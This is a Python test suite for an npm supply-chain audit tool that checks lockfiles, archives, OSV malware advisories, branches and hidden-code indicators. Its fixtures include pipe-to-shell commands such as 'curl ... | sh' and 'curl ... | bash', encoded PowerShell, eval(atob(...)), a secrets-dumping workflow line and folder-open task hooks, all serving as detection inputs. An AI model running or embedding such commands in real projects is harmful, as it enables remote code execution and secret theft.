#!/usr/bin/env python3
"""Hermetic tests, including when run before submodule checkout and npm install."""
import base64
import contextlib
from datetime import datetime, timedelta, timezone
import gzip
import hashlib
import importlib.util
import io
import json
import os
from pathlib import Path
import re
import shutil
import subprocess
import sys
import tarfile
import tempfile
import unittest
from unittest.mock import patch

sys.dont_write_bytecode = True
spec = importlib.util.spec_from_file_location('audit_npm', Path(__file__).with_name('audit_npm.py'))
audit = importlib.util.module_from_spec(spec)
spec.loader.exec_module(audit)
SRI = 'sha512-' + base64.b64encode(bytes(64)).decode()


class Indicators(unittest.TestCase):
    def inspect(self, path, data):
        findings = []
        audit.inspect_file(path, data, findings, [], {'untrusted', 'sample@1.0.0'}, required=True)
        return [item[1] for item in findings]

    def test_commands(self):
        for cmd in ('node init', 'node ./init.js', r'node ".\init.cjs"', 'node --no-warnings init',
                    'echo ready && node.exe init.mjs && echo done', 'curl example.invalid | sh',
                    'pwsh -EncodedCommand data'):
            with self.subTest(cmd=cmd):
                data = json.dumps({'scripts': {'build': cmd}}).encode()
                self.assertIn('suspicious npm command', self.inspect('package.json', data))
        escaped = br'{"scripts":{"prepare":"n\u006fde\u0020init"}}'
        self.assertIn('suspicious npm command', self.inspect('package.json', escaped))
        self.assertIn('suspicious npm command', self.inspect(
            'package.json', json.dumps({'scripts': {'build': 'node ' + '--opt ' * 40 + 'init'}}).encode()))
        self.assertFalse(self.inspect('package.json', json.dumps({'scripts': {'build': 'node ' + '--opt ' * 40 + 'x'}}).encode()))
        for cmd in ('node initialize.js', 'node scripts/init-project.js', 'npm init', 'node -v'):
            self.assertFalse(self.inspect('package.json', json.dumps({'scripts': {'install': cmd}}).encode()))

    def test_aliases_and_exact_versions(self):
        for name, value in (('untrusted', '^4.0.0'), ('substitute', 'npm:untrusted@latest'), ('alias', 'npm:untrusted'),
                            ('sample', '1.0.0'), ('substitute', 'npm:sample@1.0.0')):
            self.assertIn('agent-security dependency', self.inspect(
                'package.json', json.dumps({'optionalDependencies': {name: value}}).encode()))
        self.assertFalse(self.inspect('package.json', b'{"dependencies":{"sample":"1.0.1"}}'))

    def test_manifest_ambiguity(self):
        for data in (b'{', b'{"scripts":{},"scripts":{}}', b'{"scripts":{"test":null}}'):
            with self.assertRaises(ValueError):
                self.inspect('package.json', data)

    def test_hidden_code(self):
        self.assertFalse(self.inspect('foo.config.js', b'x' * 1000))
        self.assertIn('config line over 1000 bytes', self.inspect('site/tailwind.config.cjs', b'x' * 1001))
        self.assertIn('padded code', self.inspect('postcss.config.js', b'export {}' + b' ' * 7000 + b'x'))
        self.assertIn('padded code', self.inspect('a.ts', b' \t' * 101 + b'x'))
        self.assertFalse(self.inspect('parser.js', b'\1' + b'\t' * 500 + b'\2'))
        self.assertTrue(self.inspect('dist/main.js', b'eval(atob(value))'))
        self.assertTrue(self.inspect('dist/main.js', b'try{eval(function(s,n){return s}([1],2))}catch(e){}'))
        self.assertTrue(self.inspect('dist/main.js', b'while (!![])'))
        self.assertTrue(self.inspect('dist/main.js', b'global.i = "42-123"'))
        self.assertTrue(self.inspect('nested/setup_bun.js', b''))
        self.assertTrue(self.inspect('nested/.vscode/tasks.json', b'{"runOn":"folderOpen"}'))

    def test_unicode(self):
        for flag in audit.FLAGS:
            self.assertFalse(self.inspect('test.ts', flag))
            self.assertIn('invisible characters', self.inspect('test.ts', flag + '\u200b'.encode() * 6))
        for hidden in '\U000E0061', '\uFE01', '\u3164':
            self.assertIn('invisible characters', self.inspect('test.ts', hidden.encode() * 6))

    def test_agent_settings_and_workflows(self):
        for path, data in (('.claude/settings.json', b'{"hooks":{"SessionStart":[]}}'), ('a/.mcp.json', b'{"mcpServers":{}}'),
                           ('.github/workflows/a.yml', b'run: echo ${{ toJSON(secrets) }}'),
                           ('.github/actions/a/action.yml', b'run: curl https://example.invalid/x | bash')):
            self.assertTrue(audit.selected(path))
            self.assertEqual(len(self.inspect(path, data)), 1, path)
        for path, data in (('.claude/settings.json', b'{"permissions":{}}'), ('.github/workflows/a.yml', b'run: curl -fsSL -o tool https://example.invalid/x')):
            self.assertFalse(self.inspect(path, data))


class Lockfiles(unittest.TestCase):
    def test_bun_resolution_and_trusted_hooks(self):
        root = {'name': 'app', 'dependencies': {'test': '1.2.3'}}
        manifest = {**root, 'trustedDependencies': ['protobufjs', 'tiny-secp256k1']}
        lock = {'lockfileVersion': 1, 'workspaces': {'': root}, 'trustedDependencies': manifest['trustedDependencies'],
                'packages': {'test': ['test@1.2.3', '', {}, SRI]}}
        def parse():
            data = json.dumps(lock)[:-1] + ',}'
            return list(audit.parse_lock('bun.lock', data.encode(), manifest, {}, None))
        self.assertEqual(parse(), [('test@1.2.3', SRI)])
        lock['packages']['ms'] = ['left-pad@1.3.0', '', {}, SRI]
        with self.assertRaisesRegex(ValueError, 'ms resolves to left-pad@1.3.0'):
            parse()
        del lock['packages']['ms']
        lock['packages']['test'][1] = 'https://example.invalid/x'
        with self.assertRaises(ValueError):
            parse()
        lock['packages']['test'] = ['test@file:../elsewhere', {}]
        with self.assertRaises(ValueError):
            parse()
        lock['trustedDependencies'] = ['other']
        with self.assertRaisesRegex(ValueError, 'trustedDependencies'):
            parse()

    def test_npm_alias_and_registry(self):
        row = {'name': '@scope/actual', 'version': '2.0.1', 'integrity': SRI,
               'resolved': 'https://registry.npmjs.org/@scope/actual/-/actual-2.0.1.tgz'}
        lock = {'lockfileVersion': 3, 'packages': {'': {}, 'node_modules/alias': row}}
        def parse():
            return list(audit.parse_lock('package-lock.json', json.dumps(lock).encode(), {}, {}, None))
        with self.assertRaisesRegex(ValueError, 'alias resolves to @scope/actual'):
            parse()
        lock['packages'] = {'': {}, 'node_modules/x/node_modules/@scope/actual': row}
        self.assertEqual(parse(), [('@scope/actual@2.0.1', SRI)])
        row['resolved'] = 'https://example.invalid/p.tgz'
        with self.assertRaisesRegex(ValueError, 'resolution'):
            parse()
        lock['packages']['']['dependencies'] = {'extra': '1.0.0'}
        with self.assertRaisesRegex(ValueError, 'manifest/lock'):
            parse()

    def test_yarn_alias_and_git_pin(self):
        protocol = 'a' * 40
        url = 'https://github.com/keepkey/device-protocol.git#' + protocol
        data = ('# yarn lockfile v1\n\n"alias@npm:actual@^1":\n  version "1.0.0"\n'
                '  resolved "https://registry.yarnpkg.com/actual/-/actual-1.0.0.tgz#'
                + 'b' * 40 + '"\n  integrity ' + SRI + '\n\n"@keepkey/device-protocol@'
                + url + '":\n  version "1.0.0"\n  resolved "' + url + '"\n')
        self.assertEqual(list(audit.parse_yarn(data, protocol)), [('actual@1.0.0', SRI)])
        for changed in (data.replace(protocol, 'c' * 40), data.replace('actual-1.0.0', 'actual-2.0.0'), data.replace('alias@npm:actual@', 'ms@')):
            with self.assertRaises(ValueError):
                list(audit.parse_yarn(changed, protocol))

    def test_pinned_cli_has_no_lifecycle_scripts(self):
        cli = audit.ROOT / 'scripts/protobufjs-cli'
        manifest = json.loads((cli / 'package.json').read_bytes())
        lock = (cli / 'package-lock.json').read_bytes()
        self.assertFalse(manifest.get('scripts'))
        self.assertFalse(any(p.get('hasInstallScript') for p in json.loads(lock)['packages'].values()))
        self.assertGreater(len(list(audit.parse_lock('package-lock.json', lock, manifest, {}, None))), 0)
        self.assertIn('scripts/protobufjs-cli/package-lock.json', audit.LOCKS)


class Archives(unittest.TestCase):
    def pack(self, items):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode='w:gz') as archive:
            for path, data in items:
                info = tarfile.TarInfo(path)
                if data is None:
                    info.type = tarfile.SYMTYPE
                    info.linkname = '/tmp/untrusted'
                    archive.addfile(info)
                else:
                    info.size = len(data)
                    archive.addfile(info, io.BytesIO(data))
        data = buf.getvalue()
        sri = 'sha512-' + base64.b64encode(hashlib.sha512(data).digest()).decode()
        return sri, data

    def test_no_execution_or_extraction(self):
        manifest = b'{"name":"p","version":"1.0.0","scripts":{"install":"node init"}}'
        sri, data = self.pack([('package/package.json', manifest), ('package/./dist/file.js', b'')])
        with patch.object(subprocess, 'Popen', side_effect=AssertionError), \
                patch.object(tarfile.TarFile, 'extract', side_effect=AssertionError), \
                patch.object(tarfile.TarFile, 'extractall', side_effect=AssertionError):
            findings, hooks = audit.inspect_archive('p@1.0.0', sri, data, set())
        self.assertEqual(findings[0][1], 'suspicious npm command')
        self.assertEqual(hooks[0][2], audit.sha256(b'node init'))
        with self.assertRaisesRegex(ValueError, 'integrity'):
            audit.inspect_archive('p@1.0.0', sri, data + b'changed', set())
        with self.assertRaisesRegex(ValueError, 'identity'):
            audit.inspect_archive('p@2.0.0', sri, data, set())

    def test_unsafe_or_ambiguous_archives(self):
        manifest = ('package/package.json', b'{"name":"p","version":"1.0.0"}')
        for items in ([('package/other.js', b'')], [manifest, manifest], [manifest, ('package/file', None)],
                      [manifest, ('package/../../foo', b'')], [manifest, ('/abs/file', b'')]):
            with self.assertRaises(ValueError):
                audit.inspect_archive('p@1.0.0', *self.pack(items), set())

    def test_files_hidden_behind_the_archive_end(self):
        manifest = b'{"name":"p","version":"1.0.0"}'
        first, second = (gzip.decompress(self.pack([('package/package.json', data)])[1])
                         for data in (manifest, b'{"name":"p","version":"1.0.0","scripts":{"postinstall":"node x"}}'))
        for data in gzip.compress(first + second), gzip.compress(first) + gzip.compress(second), self.pack(
                [('package/package.json', manifest), ('package/A.js', b''), ('package/a.js', b'')])[1]:
            sri = 'sha512-' + base64.b64encode(hashlib.sha512(data).digest()).decode()
            with self.assertRaisesRegex(ValueError, 'ambiguous|only in case'):
                audit.inspect_archive('p@1.0.0', sri, data, set())

    def test_versions_younger_than_a_week_wait(self):
        now = datetime.now(timezone.utc)
        new, old = now - timedelta(days=1), now - timedelta(days=30)
        # published, date on the file, blocked
        cases = {'old@1.0.0': (old, old, False), 'renewed@1.0.0': (old, new, False), 'new@1.0.0': (new, new, True), 'fix@1.0.0': (new, new, False)}

        def reply(host, path, limit, body=None, head=False):
            published, file_date, _ = cases[path.split('/')[1] + '@1.0.0']
            if head:
                return file_date.strftime('%a, %d %b %Y %H:%M:%S GMT')
            return json.dumps({'time': {'1.0.0': published.isoformat().replace('+00:00', 'Z')}}).encode()
        report = {'findings': []}
        with patch.object(audit, 'request', side_effect=reply):
            audit.check_age(dict.fromkeys(cases, SRI), report, {'fix@1.0.0'})
        self.assertEqual([f[:2] for f in report['findings']], [['new@1.0.0', 'published less than 7 days ago']])
        with patch.object(audit, 'request', return_value=None), self.assertRaisesRegex(ValueError, 'age of old@1.0.0'):
            audit.check_age({'old@1.0.0': SRI}, report)

    def test_registry_failure_stops_queued_downloads(self):
        report = {'findings': [], 'hooks': [], 'archivesChecked': 0}
        pins = {f'example{i}@1.0.0': SRI for i in range(200)}
        with patch.object(audit, 'request', side_effect=OSError('registry down')) as fetch:
            with self.assertRaisesRegex(ValueError, 'registry down'):
                audit.scan_archives(pins, report, set())
        self.assertLessEqual(fetch.call_count, 64)
        self.assertEqual(report['archivesChecked'], 0)

    def test_no_redirect_or_bad_http(self):
        with patch.object(audit.http.client, 'HTTPSConnection') as connection:
            response = connection.return_value.getresponse.return_value
            response.status = 302
            with self.assertRaisesRegex(ValueError, '302'):
                audit.request('registry.npmjs.org', '/a', 16)
            response.status = 200
            response.read.return_value = b'x' * 17
            with self.assertRaises(ValueError):
                audit.request('registry.npmjs.org', '/a', 16)
            response.read.return_value, response.length = b'x', 5
            with patch.object(audit.time, 'sleep'), self.assertRaisesRegex(OSError, 'cut off'):
                audit.request('registry.npmjs.org', '/a', 16)
            response.length = 0
            self.assertEqual(audit.request('registry.npmjs.org', '/a', 16), b'x')


class OSV(unittest.TestCase):
    def setUp(self):
        self.report = {'osvChecked': 0, 'findings': [], 'otherAdvisories': {}}
        self.control = {'vulns': [{'id': audit.OSV_CONTROL_ID}]}

    def test_batch_pagination_and_control(self):
        def reply(host, path, limit, body):
            self.assertEqual((host, path), ('api.osv.dev', '/v1/querybatch'))
            queries = json.loads(body)['queries']
            self.assertLessEqual(len(queries), 250)
            results = []
            for query in queries:
                self.assertEqual(query['package']['ecosystem'], 'npm')
                name = query['package']['name']
                if name == 'axios':
                    self.assertEqual(query['version'], '1.14.1')
                    results.append(self.control)
                elif name == '@test/package' and 'page_token' not in query:
                    results.append({'vulns': [{'id': 'GHSA-test'}], 'next_page_token': 'next'})
                elif name == '@test/package':
                    self.assertEqual(query['page_token'], 'next')
                    results.append({'vulns': [{'id': 'MAL-2026-12345'}]})
                else:
                    results.append({})
            return json.dumps({'results': results}).encode()
        ids = {'@test/package@2.0.0'} | {f'library{i}@1.0.0' for i in range(250)}
        with patch.object(audit, 'request', side_effect=reply):
            audit.query_osv(ids, self.report)
        self.assertEqual(self.report['osvChecked'], len(ids))
        self.assertEqual(self.report['osvControl'], audit.OSV_CONTROL_ID)
        self.assertEqual(self.report['findings'], [['@test/package@2.0.0', 'OSV malware', 'MAL-2026-12345']])
        self.assertEqual(self.report['otherAdvisories'], {'@test/package@2.0.0': ['GHSA-test']})

    def test_bad_responses_cannot_clear(self):
        for result in ([], [{}, {}], [self.control, {'error': 'unknown'}], [self.control, {'vulns': 0}],
                       [self.control, {'next_page_token': []}]):
            with patch.object(audit, 'request', return_value=json.dumps({'results': result}).encode()):
                with self.assertRaises(ValueError):
                    audit.query_osv({'pkg@1.0.0'}, self.report)

    def test_rust_packages_need_their_own_control(self):
        for found, passes in ('MAL-2022-1', True), (audit.OSV_CONTROL_ID, False):
            report = {'osvChecked': 0, 'findings': [], 'otherAdvisories': {}}
            with patch.object(audit, 'request') as fetch:
                fetch.return_value = json.dumps({'results': [{'vulns': [{'id': found}]}, {'vulns': [{'id': 'MAL-1'}]}]}).encode()
                with contextlib.nullcontext() if passes else self.assertRaisesRegex(ValueError, 'control'):
                    audit.query_osv({'serde@1.0.0'}, report, 'crates.io', 'rustdecimal@1.23.1', 'MAL-2022-1')
            queries = json.loads(fetch.call_args.args[3])['queries']
            self.assertEqual({query['package']['ecosystem'] for query in queries}, {'crates.io'})
            self.assertEqual(report['findings'], [['serde@1.0.0', 'OSV malware', 'MAL-1']])

    def test_malware_without_a_malware_id(self):
        records = {'GHSA-bad': {'database_specific': {'cwe_ids': ['CWE-506']}}, 'GHSA-ok': {'database_specific': {'cwe_ids': ['CWE-20']}},
                   'RUSTSEC-1': {'database_specific': {'cwe_ids': None}}, 'GHSA-none': {}}
        self.report['otherAdvisories'] = {'xrpl@4.2.1': ['GHSA-ok', 'GHSA-bad'], 'other@1.0.0': ['RUSTSEC-1', 'GHSA-none', 'GHSA-ok']}
        with patch.object(audit, 'request', side_effect=lambda host, path, limit: json.dumps(records[path.split('/')[-1]]).encode()):
            audit.block_embedded_malware(self.report)
        self.assertEqual(self.report['findings'], [['xrpl@4.2.1', 'OSV malware', 'GHSA-bad']])

    def test_repeated_page_token(self):
        page = {'next_page_token': 'duplicate'}
        with patch.object(audit, 'request', side_effect=[
                json.dumps({'results': [self.control, page]}).encode(),
                json.dumps({'results': [page]}).encode()]):
            with self.assertRaisesRegex(ValueError, 'pagination'):
                audit.query_osv({'pkg@1.0.0'}, self.report)


class Repository(unittest.TestCase):
    def setUp(self):
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        self.root = Path(directory.name).resolve()
        self.report = {'trees': {}, 'hooks': [], 'findings': [], 'branchFiles': 0}

    def test_runtime_enforces_vault_lock(self):
        tree = self.root / 'node_modules'
        simple = tree / '@scope' / 'one'
        nested = simple / 'node_modules' / 'two'
        nested.mkdir(parents=True)
        (simple / 'package.json').write_text('{"name":"@scope/one","version":"1.0.0"}')
        (nested / 'package.json').write_text('{"name":"two","version":"2.0.0"}')
        keys = audit.scan_tree(self.root, tree, self.report, set(), {'@scope/one@1.0.0'})
        self.assertEqual(keys, {'@scope/one@1.0.0', 'two@2.0.0'})
        self.assertEqual(self.report['findings'][0][1:], ['outside Vault lock', 'two@2.0.0'])
        (nested / 'package.json').unlink()
        with self.assertRaisesRegex(ValueError, 'missing package'):
            audit.scan_tree(self.root, tree, self.report, set(), keys)

    @unittest.skipIf(os.name == 'nt', 'symlinks require Developer Mode on Windows')
    def test_links_are_rejected(self):
        tree = self.root / 'node_modules'
        tree.mkdir()
        (tree / 'package').symlink_to(self.root, target_is_directory=True)
        with self.assertRaisesRegex(ValueError, 'unexpected package link'):
            audit.scan_tree(self.root, tree, self.report, set(), set())
        (self.root / 'external').symlink_to(tree, target_is_directory=True)
        (tree / 'a').write_text('test')
        with self.assertRaisesRegex(ValueError, 'unexpected path'):
            audit.source_bytes(self.root, self.root / 'external/a')

    def test_non_default_branch_and_remote_without_checkout(self):
        def git(*args):
            return audit.git(self.root, '-c', 'user.name=Fixture', '-c', 'user.email=test@example.invalid',
                             '-c', 'commit.gpgsign=false', '-c', 'core.hooksPath=/dev/null', *args)
        git('init', '-q', '-b', 'main')
        source = self.root / 'package.json'
        source.write_text('{"scripts":{"prepare":"node init"}}')
        git('add', 'package.json')
        git('commit', '-qm', 'old')
        git('update-ref', 'refs/remotes/origin/old', 'HEAD')
        git('branch', 'old')
        source.write_text('{}')
        git('commit', '-qam', 'clean')
        self.report['commit'] = git('rev-parse', 'HEAD').decode().strip()
        audit.scan_branches(self.root, self.report, set())
        self.assertEqual(self.report['branches']['refs'], 3)
        self.assertEqual(self.report['branchFiles'], 2)
        self.assertEqual(len(self.report['findings']), 1)
        self.assertIn('old:/package.json', self.report['findings'][0][0])
        self.report['findings'] = []
        audit.scan_branches(self.root, self.report, set(), reviewed={git('rev-parse', 'old:package.json').decode().strip()})
        self.assertEqual(self.report['findings'], [])
        self.assertEqual(source.read_text(), '{}')
        self.assertEqual(git('branch', '--show-current'), b'main\n')

    def test_live_branch_inventory_requires_both_remotes(self):
        commit = 'a' * 40
        heads = (commit + '\trefs/heads/main\n').encode()
        with patch.object(subprocess, 'check_output', side_effect=[heads, heads]):
            audit.verify_heads({commit}, self.report)
        self.assertEqual(set(self.report['remoteHeads']), {'keepkey', 'BitHighlander'})
        for bad in (b'', b'no-ref', b'b' * 40 + b'\trefs/heads/stale\n'):
            with patch.object(subprocess, 'check_output', side_effect=[heads, bad]):
                with self.assertRaises(ValueError):
                    audit.verify_heads({commit}, self.report)

    def test_exit_codes_and_offline_report_isolation(self):
        def run(args, fn, code, expected, filename='source'):
            with patch.object(audit, 'ROOT', self.root), patch.object(audit, 'audit', side_effect=fn), \
                    patch.object(sys, 'argv', ['audit_npm.py'] + args), \
                    contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
                self.assertEqual(audit.main(), code)
            report = self.root / 'artifacts/npm-audit' / (filename + '.json')
            self.assertEqual(json.loads(report.read_bytes())['status'], expected)
            return report
        ok = lambda *_: None
        run([], ok, 0, 'PASS')
        report = run([], OSError('network unavailable'), 2, 'INCOMPLETE')
        run(['--offline'], ok, 0, 'OFFLINE', 'source-offline')
        self.assertEqual(json.loads(report.read_bytes())['status'], 'INCOMPLETE')
        run([], lambda r, o, result: result['findings'].append(['test', 'malware']), 1, 'BLOCKED')

    def test_release_report_requires_all_live_checks(self):
        def run(args, **changes):
            def fixture(_root, _options, report):
                report.update(locked=['p@1.0.0'], bootstrap=['yarn@1.22.22'], branchFiles=1,
                              remoteHeads={'keepkey': {}, 'BitHighlander': {}},
                              archivesChecked=2, osvChecked=2, osvControl=audit.OSV_CONTROL_ID)
                report.update(changes)
            with patch.object(audit, 'ROOT', self.root), patch.object(audit, 'audit', side_effect=fixture), \
                    patch.object(sys, 'argv', ['audit_npm.py', '--report', 'release', *args]), \
                    contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
                code = audit.main()
            status = json.loads((self.root / 'artifacts/npm-audit/release.json').read_bytes())['status']
            return code, status
        full = ['--branches', '--archives']
        self.assertEqual(run(full), (0, 'PASS'))
        for args in ([], ['--branches'], ['--archives']):
            self.assertEqual(run(args), (2, 'INCOMPLETE'))
        for change in ({'archivesChecked': 1}, {'osvChecked': 1}, {'osvControl': ''},
                       {'branchFiles': 0}, {'remoteHeads': {'keepkey': {}}}):
            self.assertEqual(run(full, **change), (2, 'INCOMPLETE'))


class WholeAudit(unittest.TestCase):
    """The real main() on a tiny repository, with a fake registry and a fake OSV. Whoever unplugs a check, a lock
    or a folder makes one of these planted problems pass, and that fails here."""

    def setUp(self):
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        self.root = Path(directory.name).resolve()
        self.archives, self.advisories, self.fresh = {}, {}, None
        for number, path in enumerate(audit.LOCKS):
            folder, lib = str(Path(path).parent), f'lib{number}'
            manifest = self.root / folder / 'package.json'
            if manifest.exists():  # device-protocol has a Yarn and an npm lock for the same packages
                lib = next(iter(json.loads(manifest.read_text())['dependencies']))
            data = self.archives.setdefault(lib, self.archive(lib))
            depends = {'dependencies': {lib: '1.0.0'}}
            trusted = {'trustedDependencies': ['protobufjs', 'tiny-secp256k1']} if path.endswith('bun.lock') else {}
            self.write(f'{folder}/package.json', {'name': Path(folder).name, 'version': '1.0.0', **depends, **trusted})
            if path.endswith('bun.lock'):
                self.write(path, {'lockfileVersion': 1, 'workspaces': {'': {'name': Path(folder).name, **depends}}, **trusted,
                                  'packages': {lib: [f'{lib}@1.0.0', '', {}, self.sri(data)]}})
            elif path.endswith('yarn.lock'):
                self.write(path, f'# yarn lockfile v1\n\n\n{lib}@1.0.0:\n  version "1.0.0"\n  resolved '
                                 f'"https://registry.yarnpkg.com/{lib}/-/{lib}-1.0.0.tgz"\n  integrity {self.sri(data)}\n')
            else:
                self.write(path, {'lockfileVersion': 3, 'packages': {'': {'name': Path(folder).name, **depends}, f'node_modules/{lib}': {
                    'version': '1.0.0', 'resolved': f'https://registry.npmjs.org/{lib}/-/{lib}-1.0.0.tgz', 'integrity': self.sri(data)}}})
        self.write(audit.OSMOSIS + '/package.json', {})
        self.write('scripts/npm-audit-integrity.json', {})
        self.write('scripts/npm-reviewed.txt', '# who and when\n' + ''.join(f'{lib}@1.0.0\n' for lib in self.archives))
        self.write('scripts/npm-malware-indicators.txt', '\n'.join([audit.OSV_CONTROL, *(f'bad{i}' for i in range(120))]))
        self.write(audit.VAULT + '/zcash-cli/Cargo.lock', ''.join(
            f'[[package]]\nname = "crate{i}"\nversion = "1.0.0"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n\n' for i in range(102)))
        self.write('.gitignore', 'node_modules\n_build\nartifacts\n')
        parents = [(audit.OSMOSIS, []), *((m, [audit.OSMOSIS] if audit.OSMOSIS.startswith(m) else []) for m in audit.MODULES), ('.', audit.MODULES)]
        for repo, links in parents:
            self.git(repo, 'init', '-q', '-b', 'main')
            for link in links:
                head = self.git(link, 'rev-parse', 'HEAD').decode().strip()
                self.git(repo, 'update-index', '--add', '--cacheinfo', f'160000,{head},{Path(os.path.relpath(self.root / link, self.root / repo)).as_posix()}')
            self.git(repo, 'add', '.')
            self.git(repo, 'commit', '-qm', 'x')

    @staticmethod
    def archive(name, *extra):
        buffer = io.BytesIO()
        with tarfile.open(fileobj=buffer, mode='w:gz') as archive:
            for path, data in [('package.json', json.dumps({'name': name, 'version': '1.0.0'}).encode()), *extra]:
                info = tarfile.TarInfo('package/' + path)
                info.size = len(data)
                archive.addfile(info, io.BytesIO(data))
        return buffer.getvalue()

    @staticmethod
    def sri(data):
        return 'sha512-' + base64.b64encode(hashlib.sha512(data).digest()).decode()

    def write(self, path, value):
        file = self.root / path
        file.parent.mkdir(parents=True, exist_ok=True)
        file.write_text(value if isinstance(value, str) else json.dumps(value))
        return file

    def git(self, repo, *args):
        return subprocess.check_output(
            ['git', '-c', 'user.name=t', '-c', 'user.email=t@example.invalid', '-c', 'commit.gpgsign=false', '-c', 'core.hooksPath=/dev/null',
             '-c', 'advice.addEmbeddedRepo=false', '-C', str(self.root / repo), *args], stderr=subprocess.DEVNULL)

    def reply(self, host, path, limit, body=None, head=False):
        if host == 'registry.npmjs.org':
            name = path.split('/')[1]
            if head:
                return 'Thu, 01 Jan 2099 00:00:00 GMT' if name == self.fresh else 'Thu, 01 Jan 2026 00:00:00 GMT'
            if path == f'/{name}':
                return json.dumps({'time': {'1.0.0': '2099-01-01T00:00:00Z'}}).encode()
            return self.archives[name]
        if path.startswith('/v1/vulns/'):
            return json.dumps({'database_specific': {'cwe_ids': ['CWE-506'] if 'steals' in path else []}}).encode()
        results = []
        for query in json.loads(body)['queries']:
            key = f"{query['package']['name']}@{query['version']}"
            control = {audit.OSV_CONTROL: audit.OSV_CONTROL_ID, 'rustdecimal@1.23.1': 'MAL-2022-1'}.get(key)
            found = [control] if control else self.advisories.get(key, [])
            results.append({'vulns': [{'id': i} for i in found]} if found else {})
        return json.dumps({'results': results}).encode()

    def audit(self, *args):
        heads = {'keepkey': {}, 'BitHighlander': {}}
        with patch.object(audit, 'ROOT', self.root), patch.object(audit, 'request', side_effect=self.reply), \
                patch.object(audit, 'verify_heads', lambda trees, report: report.update(remoteHeads=heads)), \
                patch.object(audit, 'BOOTSTRAP', {}), patch.object(sys, 'argv', ['audit_npm.py', *args]), \
                contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
            code = audit.main()
        name = args[args.index('--report') + 1] if '--report' in args else 'source'
        return code, json.loads((self.root / f'artifacts/npm-audit/{name}.json').read_text())

    def expect(self, text, *args, code=1):
        got, report = self.audit(*args)
        self.assertEqual(got, code, report.get('error') or report['findings'])
        self.assertIn(text, json.dumps(report.get('error') or report['findings']))

    def test_clean_repository_passes_and_covers_everything(self):
        code, report = self.audit('--branches', '--archives', '--report', 'release')
        self.assertEqual((code, report['status']), (0, 'PASS'), report.get('error'))
        self.assertEqual((sorted(report['locks']), len(audit.LOCKS)), (sorted(audit.LOCKS), 8))
        self.assertEqual(report['locked'], sorted(f'{lib}@1.0.0' for lib in self.archives))
        self.assertEqual((report['archivesChecked'], report['osvChecked']), (len(self.archives),) * 2)
        self.assertEqual(sorted(report['sourceFiles']), sorted(('.', *audit.MODULES, audit.OSMOSIS)))
        self.assertEqual((len(report['rust']['crates']), report['uncommitted']), (102, []))
        self.assertGreater(report['branchFiles'], 0)

    def test_windows_line_endings(self):
        """Git for Windows, GitHub's included, checks text files out with CRLF."""
        for name in (*audit.LOCKS, audit.VAULT + '/zcash-cli/Cargo.lock', 'scripts/npm-reviewed.txt', 'scripts/npm-malware-indicators.txt'):
            file = self.root / name
            file.write_bytes(b'\r\n'.join(file.read_bytes().splitlines() + [b'']))
        self.expect('[]', code=0)

    def test_malware_databases_and_archives(self):
        for key, advisory in ('lib5@1.0.0', 'MAL-1'), ('lib5@1.0.0', 'GHSA-steals'), ('crate7@1.0.0', 'MAL-1'):
            self.advisories = {key: [advisory]}
            self.expect('OSV malware')
        self.advisories = {'lib5@1.0.0': ['GHSA-ordinary']}
        self.expect('[]', code=0)
        lock = self.root / audit.LOCKS[5]
        clean, bad = self.archives['lib5'], self.archive('lib5', ('x.js', b'eval(atob(1))'))
        lock.write_text(lock.read_text().replace(self.sri(clean), self.sri(bad)))
        self.expect('integrity', '--archives', code=2)
        self.archives['lib5'] = bad
        self.expect('dynamic execution', '--archives')
        self.write('scripts/npm-reviewed.txt', '')
        self.advisories = {'lib5@1.0.0': ['MAL-1']}
        self.expect('OSV malware')

    def test_a_fresh_version_waits_before_anyone_installs_it(self):
        self.fresh = 'lib5'
        self.expect('less than 7 days ago')
        reviewed = self.root / 'scripts/npm-reviewed.txt'
        reviewed.write_text(reviewed.read_text().replace('lib5@1.0.0', 'lib5@1.0.0 urgent: closes a hole'))
        self.expect('[]', code=0)

    def test_every_repository_is_read(self):
        files = {'new.mjs': 'eval(atob(1))', 'x.tsx': 'eval(atob(1))', 'setup_bun.js': '', '.github/workflows/x.yml': 'shai-hulud',
                 '.claude/settings.json': '{"hooks":{}}', '.vscode/tasks.json': '{"runOn":"folderOpen"}', 'a.config.cjs': 'x' * 1001}
        planted = {os.path.normpath(f'{folder}/{name}'): text for folder in ('.', *audit.MODULES, audit.OSMOSIS) for name, text in files.items()}
        for path, text in planted.items():
            self.write(path, text)
        code, report = self.audit()
        self.assertEqual((code, {finding[0] for finding in report['findings']}), (1, set(planted)))
        self.assertTrue(report['uncommitted'])
        for path in planted:
            (self.root / path).unlink()
        self.git('.', 'checkout', '-qb', 'old')
        self.write('package.json', {'scripts': {'x': 'node init'}})
        self.git('.', 'add', '.')
        self.git('.', 'commit', '-qm', 'bad')
        self.git('.', 'checkout', '-q', 'main')
        self.expect('[]', code=0)
        self.expect('suspicious npm command', '--branches')

    def test_installed_staged_and_packaged_files(self):
        tree, package = audit.VAULT + '/node_modules/lib0', {'name': 'lib0', 'version': '1.0.0'}
        self.expect('missing or linked tree', '--installed', code=2)
        self.write(tree + '/package.json', package)
        self.expect('[]', '--installed', code=0)
        planted = self.write(tree + '/dist/x.js', 'eval(atob(1))')
        self.expect('dynamic execution', '--installed')
        planted.unlink()
        self.write(tree + '/node_modules/new/package.json', {'name': 'new', 'version': '1.0.0'})
        self.advisories['new@1.0.0'] = ['MAL-2']
        self.expect('OSV malware', '--installed')

        staged = audit.VAULT + '/_build/_ext_modules'
        self.write(staged + '/lib0/package.json', package)
        self.expect('[]', '--staged', code=0)
        for path, reason in ('lib0/added.css', 'not the file in the pinned archive'), ('lib0.js', 'file outside any package'):
            planted = self.write(f'{staged}/{path}', 'x')
            self.expect(reason, '--staged')
            planted.unlink()
        self.write(staged + '/lib1/package.json', {'name': 'lib1', 'version': '1.0.0'})
        self.expect('outside Vault lock', '--staged')

        app = 'artifacts/app'
        modules = str(self.root / app / 'node_modules')
        self.write(app + '/node_modules/lib0/package.json', package)
        self.expect('index.js', '--bundle', modules, code=2)
        self.write(app + '/bun/index.js', 'start()')
        self.write(app + '/views/main/index.js', 'start()')
